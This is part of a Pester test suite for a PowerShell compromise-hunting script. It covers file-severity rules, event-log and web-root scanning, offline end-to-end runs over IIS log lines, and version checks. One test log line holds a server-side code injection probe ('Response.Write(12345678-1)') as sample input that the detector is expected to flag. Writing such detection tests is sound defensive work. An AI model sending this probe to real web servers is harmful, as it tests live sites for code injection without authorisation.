        @{ Name = 'winsvc.exe';  Recent = $true;  Signed = $true;  Sev = 'High' }
    ) {
        Get-IocFileSeverity $Name $Recent $Signed | Should -Be $Sev
    }
    It 'finds no signer for an unsigned file or for a name that is not generic' -Skip:($env:OS -ne 'Windows_NT') {
        $unsigned = Join-Path $TestDrive 'install.ps1'; Set-Content -LiteralPath $unsigned -Value 'Write-Output 1'
        Get-GenericNameSigner (Get-Item -LiteralPath $unsigned) | Should -BeNullOrEmpty
        # A signed Windows binary under another name: the signature is not even looked at.
        Get-GenericNameSigner (Get-Item -LiteralPath (Join-Path $env:SystemRoot 'System32\cmd.exe')) | Should -BeNullOrEmpty
    }
    It 'reads each event log once' {
        ([regex]::Matches($Source, "Get-Evt -LogName 'Security' -Id 4688")).Count                               | Should -Be 1
        ([regex]::Matches($Source, "Get-Evt -LogName 'Microsoft-Windows-Sysmon/Operational'")).Count            | Should -Be 1
        ([regex]::Matches($Source, "Get-Evt -LogName 'Microsoft-Windows-PowerShell/Operational' -Id 4104")).Count | Should -Be 1
    }
    It 'walks each web root once' {
        ([regex]::Matches($Source, 'Get-ChildItem -LiteralPath \$r -Recurse')).Count | Should -Be 1
    }
}


Describe 'End-to-end run in offline mode' -Skip:($env:OS -ne 'Windows_NT') {
    BeforeAll {
        $script:PsExe = (Get-Process -Id $PID).Path
        $script:E2eHdr = '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status sc-bytes'
        # Runs the real script in a child process over a folder holding one log file; -Lock keeps that file unreadable meanwhile.
        function Invoke-Hunt([string[]]$Lines, [switch]$Lock) {
            $id = [guid]::NewGuid().ToString('N')
            $logs = Join-Path $TestDrive "e2e-logs-$id"; $out = Join-Path $TestDrive "e2e-out-$id"
            New-Item -ItemType Directory -Path $logs | Out-Null
            $log = Join-Path $logs 'u_ex261209.log'
            [System.IO.File]::WriteAllLines($log, [string[]]$Lines)
            $hold = $null
            if ($Lock) { $hold = [IO.FileStream]::new($log, [IO.FileMode]::Open, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None) }
            try {
                & $PsExe -NoProfile -ExecutionPolicy Bypass -File $ScriptPath -LogPath $logs -OnlyIisLogs -ExitCode -OutDir $out -Since '2026-12-01' | Out-Null
                $code = $LASTEXITCODE
            } finally { if ($hold) { $hold.Dispose() } }
            $csv = @(Get-ChildItem -LiteralPath $out -Filter *.csv)
            [pscustomobject]@{ Code = $code; Rows = @(Import-Csv -LiteralPath $csv[0].FullName) }
        }
    }

    It 'reports a calculated-output probe as High and exits 2' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:05:00 203.0.113.9 GET /x.aspx p=Response.Write(12345678-1) curl 200 10')
        $r.Code | Should -Be 2
        $hit = @($r.Rows | Where-Object { $_.RuleId -eq 'NEM-HTTP-003' })
        $hit.Count       | Should -Be 1
        $hit[0].Severity | Should -Be 'High'
        $hit[0].SourceIP | Should -Be '203.0.113.9'
    }
    It 'exits 3 on clean logs, because the host itself was not inspected' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:00:01 192.0.2.10 GET /index.html - Mozilla 200 300')
        $r.Code | Should -Be 3
        @($r.Rows | Where-Object { $_.Severity -ne 'Info' }).Count | Should -Be 0
    }
    It 'records a log file it could not open as a coverage gap' {
        $r = Invoke-Hunt @($E2eHdr, '2026-12-09 10:00:01 192.0.2.10 GET /index.html - Mozilla 200 300') -Lock
        $gap = @($r.Rows | Where-Object { $_.Check -like 'Coverage:*' -and $_.Detail -match 'Read failed' -and $_.Detail -match 'u_ex261209\.log' })
        $gap.Count | Should -Be 1
        $gap[0].EvidenceType | Should -Be 'CoverageGap'
    }
}


Describe 'Version' {
    It 'uses one version number in the script and the changelog' {
        $Source -match '(?m)^\$ScriptVersion = ''(\d+\.\d+\.\d+)''' | Should -BeTrue
        $v = [regex]::Escape($Matches[1])
        $Source | Should -Match "Version:\s+$v"
        $Source | Should -Not -Match 'Hunt v\d+\.\d+\.\d+'   # the banner prints the variable, not a second literal
        (Get-Content -LiteralPath (Join-Path $PSScriptRoot '..\CHANGELOG.md') -Raw) | Should -Match "(?m)^## \[$v\]"
    }
}
